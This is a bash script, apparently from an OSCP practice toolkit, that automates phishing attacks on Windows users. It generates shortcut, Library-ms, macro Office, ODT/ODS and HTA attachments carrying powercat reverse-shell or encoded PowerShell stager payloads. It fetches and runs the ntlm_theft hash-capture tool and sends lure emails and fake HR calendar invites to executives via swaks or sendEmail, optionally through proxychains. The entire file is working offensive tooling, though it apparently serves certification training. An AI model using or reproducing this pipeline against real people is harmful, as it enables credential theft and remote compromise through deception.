#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")
# shellcheck source=~/oscp/scripts/common/network.sh
source $SCRIPTDIR/network.sh
# shellcheck source=~/oscp/scripts/common/reverse_shell.sh
source $SCRIPTDIR/reverse_shell.sh
# shellcheck source=~/oscp/scripts/common/.env
source $SCRIPTDIR/.env

get_config_library() {
    if [[ -z "$http_ip" ]]; then
        echo "Please set the http ip first"
        return 1
    fi
    local config_file="config.Library-ms"
    cp $SCRIPTDIR/../xml/$config_file .
    sed -E -i 's/\{http_ip\}/'$http_ip'/g' $config_file
    sed -E -i 's/\{http_port\}/'$http_port'/g' $config_file
}

generate_windows_shortcut() {
    if [[ -z "$cmd" ]] && [[ -z "$use_icon_location" ]]; then
        cmd=$(get_powercat_reverse_shell)
    else
        echo "Using cmd=$cmd"
    fi
    if [[ -z "$shortcut_name" ]]; then
        shortcut_name=$1
        if [[ -z "$shortcut_name" ]]; then
            shortcut_name="automatic_configuration.lnk"
        fi
    fi
    cp $SCRIPTDIR/../ps1/windows_shortcut.ps1 .
    #local target_path="${cmd%% *}"
    #local arguments="${cmd#* }"
    #target_path=$(escape_sed "$target_path")
    local arguments="$cmd"
    local target_path=""
    if [[ ! -z $use_icon_location ]] && [[ $use_icon_location == "true" ]]; then
        target_path="%WINDIR%"
        arguments=""
        icon_location="\\\\$host_ip\\tools\\nc.ico"
        sed -E -i 's/#\$shortcut\.IconLocation/$shortcut.IconLocation/g' windows_shortcut.ps1
     else
        #take note, there is a 260 maximum shortcut target limit     
        target_path="cmd.exe"
        arguments="/c $cmd"
        icon_location=""
        sed -E -i '/\$shortcut\.IconLocation/d' windows_shortcut.ps1
    fi
    icon_location=$(escape_sed "$icon_location")
    sed -E -i 's/\{icon_location\}/'"$icon_location"'/g' windows_shortcut.ps1
    target_path=$(escape_sed "$target_path")
    sed -E -i 's/\{target_path\}/'"$target_path"'/g' windows_shortcut.ps1
    arguments=$(escape_sed "$arguments")
    sed -E -i 's/\{arguments\}/'"$arguments"'/g' windows_shortcut.ps1
    sed -E -i 's/\{shortcut_name\}/'"$shortcut_name"'/g' windows_shortcut.ps1
    local run_shortcut=$(cat windows_shortcut.ps1)
    run_shortcut=$(encode_powershell "$run_shortcut")
    ssh $windows_username@$windows_computername "$run_shortcut"
    if [[ ! -d "shortcuts" ]]; then
        mkdir shortcuts
    fi
    scp "$windows_username@$windows_computername:c:/users/$windows_username/$shortcut_name" shortcuts
    cp "shortcuts/$shortcut_name" . # offsec might expect it in this location rather than looking at the actual URL
}

run_ntlm_theft() {

    local url="https://github.com/Greenwolf/ntlm_theft/archive/refs/heads/master.zip"
    if [[ ! -d ntlm_theft ]]; then
        echo "Downloading ntlm_theft tool."
        wget $url -O ntlm_theft.zip
        unzip ntlm_theft.zip -d .
        mv ntlm_theft-master ntlm_theft
        rm ntlm_theft.zip
    else
        echo "ntlm_theft directory already exists, skipping download."

    fi
    if [[ -z "$host_ip" ]]; then
        echo "Host IP is not set."
        return 1
    fi    
    pushd ntlm_theft || exit 1
    python3 ntlm_theft.py -s $host_ip -g all -f test
    popd || exit 1

}

initialize_phising_email() {
    if [[ -z "$target_email" ]]; then
        echo "Target email is not set. Please set it before sending the email."
        return 1
    fi
    if [[ -z "$sender_email" ]]; then
        echo "Sender email is not set. Please set it before sending the email."
        return 1
    fi
    if [[ -z "$smtp_server" ]]; then
        echo "SMTP server is not set. Please set it before sending the email."
        return 1
    fi
    if [[ -z "$smtp_username" ]]; then
        echo "SMTP username is not set. Ensure that this is your intention."
    fi
    if [[ -z "$smtp_password" ]]; then
        echo "SMTP password is not set. Ensure that this is your intention"
    fi
    if [[ -z "$email_header" ]]; then
        echo "Creating email header file."
        email_header="Subject: Staging Script"
    fi    
}
send_phishing_email() {

    if [[ -z "$attachment_type" ]]; then
        attachment_type="shortcut"
    fi
    local attach_type_option=""
    if [[ "$attachment_type" == "shortcut" ]]; then
        get_config_library
        generate_windows_shortcut
        attachment=config.Library-ms
    elif [[ "$attachment_type" == "doc" ]]; then
        get_word_macro
        attach_type_option="--attach-type application/msword"
        if [[ -z "$attachment" ]] || [[ ! -f "$attachment" ]]; then
            echo "Attachment file not found. Please generate the Word attachment first."
            return 1
        fi
    elif [[ "$attachment_type" == "xls" ]]; then
        get_xls_macro
        attach_type_option="--attach-type application/vnd.ms-excel"
        if [[ -z "$attachment" ]] || [[ ! -f "$attachment" ]]; then
            echo "Attachment file not found. Please generate the Excel attachment first."
            return 1
        fi
    elif [[ "$attachment_type" == "xlsm" ]]; then
        get_xls_macro
        attach_type_option="--attach-type application/vnd.ms-excel.sheet.macroEnabled.12"
        if [[ -z "$attachment" ]] || [[ ! -f "$attachment" ]]; then
            echo "Attachment file not found. Please generate the Excel attachment first."
            return 1
        fi
    elif [[ "$attachment_type" == "odt" ]]; then
        generate_odt
        attach_type_option="--attach-type application/vnd.oasis.opendocument.text"
    elif [[ "$attachment_type" == "ods" ]]; then
        generate_ods
        attach_type_option="--attach-type application/vnd.oasis.opendocument.spreadsheet"
    elif [[ "$attachment_type" == "hta" ]]; then
        generate_hta
        echo "Please click here http://$http_ip:$http_port/$attachment to download the attachment." > email_body.txt
        attach_type_option="--attach-type application/hta"
    fi
    if ! initialize_phising_email; then
        echo "Failed to initialize phishing email."
        return 1
    fi
    if [[ ! -f email_body.txt ]]; then
        echo "Creating email body file."
        echo "Hey!" > email_body.txt
        echo "Please install the new security feature for your workstation" >> email_body.txt
        echo "For this, download the attachment file, double-click on it, and execute the configuration shortcut within. Thanks!" >> email_body.txt
    fi
    local smtp_authentication=""
    if [[ ! -z "$smtp_username" ]] && [[ ! -z "$smtp_password" ]]; then
        smtp_authentication="--auth LOGIN --auth-user $smtp_username --auth-password $smtp_password"
    fi
    local proxychain_command=""
    if [[ ! -z $use_proxychain ]] && [[ $use_proxychain == "true" ]]; then
        proxychain_command="proxychains -q "
        echo "Using proxychains for sending email."
    else
        proxychain_command=""
    fi
    local attachment_option="--attach @$attachment"
    if [[ $attachment_type == "hyperlink" ]]; then
        attachment_option=""
    fi
    ${proxychain_command}swaks -t $target_email --from $sender_email $attach_type_option $attachment_option --header "$email_header" --body @email_body.txt $swaks_additional_options --server $smtp_server $smtp_authentication
}

get_default_phising_command() {
    local target_architecture=x86
    local force_download=true
    if [[ -z "$windows_download_type" ]]; then
        local windows_download_type=bitsadmin
    fi
    set_powershell_interactive_shell_memory
    get_installutil_bypass_stager
    cmd=$(encode_powershell "$output_cmd")
    echo "$cmd"
}

get_word_macro() {
    if [[ -z $cmd ]]; then
        get_default_phising_command
    fi
    cp $SCRIPTDIR/../python/generate_macro.py .
    python3 generate_macro.py doc "$cmd" $((RANDOM % 26))

}

get_xls_macro() {
    if [[ -z $cmd ]]; then
        get_default_phising_command
    fi
    cp $SCRIPTDIR/../python/generate_macro.py .
    python3 generate_macro.py xls "$cmd" $((RANDOM % 26))

}



generate_odt() {
    echo "Generating ODT file with reverse shell payload."
    cp $SCRIPTDIR/../python/generate_od.py .
    cp $SCRIPTDIR/../xml/content.xml .
    cp $SCRIPTDIR/../xml/manifest.xml .
    cp $SCRIPTDIR/../xml/script-lb.xml .
    cp $SCRIPTDIR/../xml/script-lc.xml .
    generate_windows_shortcut
    if [[ ! -z "$payload_options" ]] && [[ "$payload_options" == "random_file" ]]; then
        attachment="output_$RANDOM.odt"
    else
        attachment="output.odt"
    fi
    random_main_name="Main$RANDOM"
    sed -i "s/Main/$random_main_name/g" content.xml
    python3 generate_od.py "$attachment" "http://$http_ip:$http_port/shortcuts/$shortcut_name" "$cmd" "$random_main_name"

}

generate_ods() {
    echo "Generating ODS file with reverse shell payload."
    cp $SCRIPTDIR/../python/generate_od.py .
    cp $SCRIPTDIR/../xml/content_ods.xml content.xml
    cp $SCRIPTDIR/../xml/manifest.xml .
    cp $SCRIPTDIR/../xml/script-lb.xml .
    cp $SCRIPTDIR/../xml/script-lc.xml .    
    sed -E -i 's/opendocument\.text/opendocument\.spreadsheet/g' manifest.xml
    generate_windows_shortcut
    random_number=$RANDOM
    if [[ ! -z "$payload_options" ]] && [[ "$payload_options" == "random_file" ]]; then
        attachment="output_$random_number.ods"
    else
        attachment="output.ods"
    fi
    random_main_name="Main$random_number"
    sed -i "s/Main/$random_main_name/g" content.xml
    python3 generate_od.py "$attachment" "http://$http_ip:$http_port/shortcuts/$shortcut_name" "$cmd" "$random_main_name"

}

if [[ "${BASH_SOURCE[0]}" == "$0" ]]; then
    if [[ -z "$windows_username" ]] || [[ -z "$windows_computername" ]]; then
        echo "Windows username and computer name must be set before running this script."
        exit 1
    fi
    if [[ "$1" == "get_config_library" ]]; then
        host_ip=127.0.0.1
        get_config_library
        exit 0
    elif [[ "$1" == "generate_windows_shortcut" ]]; then
        host_ip=127.0.0.1
        http_ip=127.0.0.1
        generate_windows_shortcut "$2"
        exit 0
    fi
    echo "Usage: $0 {get_config_library|generate_windows_shortcut [shortcut_name]}"
fi

create_email_from_template() {
    if [[ -z $EVENT_TEXT ]]; then
        generate_event_text
        echo "EVENT_TEXT is not set. Using default event text."
    fi
    if [[ -z $EVENT_URL ]]; then
        if [[ -z $host_ip ]]; then
            host_ip=$(get_host_ip)
        fi
        EVENT_URL="http://$host_ip"
        echo "EVENT_URL is not set. Using default event URL: $EVENT_URL"
    fi
    if [[ -z $email_filename ]]; then
        email_filename="email-template.html"
        echo "email_filename is not set. Using default: $email_filename"
    fi
    cp $SCRIPTDIR/../html/email-template.html "$email_filename"
    local EVENT_TEXT_ESCAPED=$(echo "$EVENT_TEXT" | sed -z 's/\n/<br>/g')
    EVENT_TEXT_ESCAPED=$(escape_sed "$EVENT_TEXT_ESCAPED")
    local EVENT_URL_ESCAPED=$(escape_sed "$EVENT_URL")
    echo "EVENT_TEXT_ESCAPED: $EVENT_TEXT_ESCAPED"
    echo "EVENT_URL_ESCAPED: $EVENT_URL_ESCAPED"
    sed -E -i -z "s/\{EVENT_TEXT\}/$EVENT_TEXT_ESCAPED/g" "$email_filename"
    sed -E -i "s/\{EVENT_URL\}/$EVENT_URL_ESCAPED/g" "$email_filename"

}

create_meeting_from_template() {
    if [[ -z $ics_filename ]]; then
        ics_filename="calendar-template.ics"
        echo "ics_filename is not set. Using default: $ics_filename"
    fi
    cp $SCRIPTDIR/../ics/calendar-template.ics "$ics_filename"
    if [[ -z $domain ]]; then
        domain="example.com"
        echo "Domain is not set. Using default domain: $domain"
    fi
    if [[ -z $DTSTART ]]; then
        DTSTART=$(date -u +"%Y%m%dT%H%M%SZ")
        echo "DTSTART is not set. Using current UTC time: $DTSTART"
    fi
    if [[ -z $DTEND ]]; then
        STARTDATE=$(python3 -c "from datetime import datetime; print((datetime.fromisoformat('$DTSTART')).isoformat())")
        DTEND=$(date -u -d "$STARTDATE + 1 hour" +"%Y%m%dT%H%M%SZ")
        echo "DTEND is not set. Using DTSTART + 1 hour: $DTEND"
    fi
    if [[ -z $DTSTAMP ]]; then
        DTSTAMP=$(date -u +"%Y%m%dT%H%M%SZ")
        echo "DTSTAMP is not set. Using current UTC time: $DTSTAMP"
    fi
    if [[ -z $ORGNAIZER_NAME ]]; then
        ORGANIZER_NAME="Organizer"
        echo "ORGANIZER_NAME is not set. Using default: $ORGANIZER_NAME"
    fi
    if [[ -z $ORGANIZER_EMAIL ]]; then
        ORGANIZER_EMAIL="organizer@$domain"
        echo "ORGANIZER_EMAIL is not set. Using default: $ORGANIZER_EMAIL"
    fi
    UUID=$(uuidgen)
    if [[ -z $ATTENDEES ]]; then
        generate_meeting_attendees        
    fi
    if [[ -z $DESCRIPTION ]]; then
        DESCRIPTION="Meeting Description"
    fi
    if [[ -z $SUMMARY ]]; then
        SUMMARY="Meeting Summary"
    fi
    DTSTART_ESCAPED=$(escape_sed "$DTSTART")
    DTEND_ESCAPED=$(escape_sed "$DTEND")
    DTSTAMP_ESCAPED=$(escape_sed "$DTSTAMP")
    ORGANIZER_NAME_ESCAPED=$(escape_sed "$ORGANIZER_NAME")
    ORGANIZER_EMAIL_ESCAPED=$(escape_sed "$ORGANIZER_EMAIL")
    UUID_ESCAPED=$(escape_sed "$UUID")
    ATTENDEES_ESCAPED=$(echo -n "$ATTENDEES" | sed -z 's/\n/\\n/g')
    DESCRIPTION_ESCAPED=$(escape_sed "$DESCRIPTION")
    SUMMARY_ESCAPED=$(escape_sed "$SUMMARY")
    sed -E -i "s/\{DTSTART\}/$DTSTART_ESCAPED/g" "$ics_filename"
    sed -E -i "s/\{DTEND\}/$DTEND_ESCAPED/g" "$ics_filename"
    sed -E -i "s/\{DTSTAMP\}/$DTSTAMP_ESCAPED/g" "$ics_filename"
    sed -E -i "s/\{ORGANIZER_NAME\}/$ORGANIZER_NAME_ESCAPED/g" "$ics_filename"
    sed -E -i "s/\{ORGANIZER_EMAIL\}/$ORGANIZER_EMAIL_ESCAPED/g" "$ics_filename"
    sed -E -i "s/\{UID\}/$UUID_ESCAPED/g" "$ics_filename"
    sed -E -i "s/\{ATTENDEES\}/$ATTENDEES_ESCAPED/g" "$ics_filename"
    sed -E -i "s/\{DESCRIPTION\}/$DESCRIPTION_ESCAPED/g" "$ics_filename"
    sed -E -i "s/\{SUMMARY\}/$SUMMARY_ESCAPED/g" "$ics_filename"

}

generate_event_text() {
    EVENT_TEXT="Dear colleague,

We would like to inform you about an important HR meeting regarding recent company-wide changes and policies. Your attendance is highly encouraged as we will be discussing essential updates that impact all employees.

Topics will include:

- Organizational restructuring
- New employee benefits package
- Updates to leave policies
- Changes to the remote work policy

This meeting is a priority and will be your opportunity to ask any questions or raise concerns.

We look forward to your participation.

Best regards,
HR Team"
    
}
generate_meeting_attendees() {
    if [[ -z $domain ]]; then
        domain="example.com"
        echo "Domain is not set. Using default domain: $domain"
    fi
    if [[ -z $ATTENDEES_LIST ]]; then
        ATTENDEES_LIST=("ceo@$domain" "cfo@$domain" "cto@$domain")
    fi
    local attendees=""
    for i in "${ATTENDEES_LIST[@]}"; do
        attendees+="ATTENDEE;CUTYPE=INDIVIDUAL;ROLE=REQ-PARTICIPANT;PARTSTAT=ACCEPTED;RSVP=FALSE;X-NUM-GUESTS=0;CN=$i:mailto:$i"$'\n'
    done
    ATTENDEES=$(echo -n "$attendees")
    echo "Generated attendees list: $ATTENDEES"

}

run_send_phising_calendar_invite() {
    create_email_from_template
    create_meeting_from_template
    if [[ -z $email_header ]]; then
        email_header="Subject: Urgent HR meeting"
        echo "Email header is not set. Using default: $email_header"
    fi
    if ! initialize_phising_email; then
        echo "Failed to initialize phishing email."
        return 1
    fi

    local smtp_authentication=""
    if [[ ! -z "$smtp_username" ]] && [[ ! -z "$smtp_password" ]]; then
        smtp_authentication="--auth LOGIN --auth-user $smtp_username --auth-password $smtp_password"
    fi
    local proxychain_command=""
    if [[ ! -z $use_proxychain ]] && [[ $use_proxychain == "true" ]]; then
        proxychain_command="proxychains -q "
        echo "Using proxychains for sending email."
    else
        proxychain_command=""
    fi    
    ${proxychain_command}sendEmail -s "$smtp_server" -t "$target_email" -f "$sender_email" -u $email_header -o message-content-type=html -o message-file="$email_filename" -a "$ics_filename" $smtp_authentication

}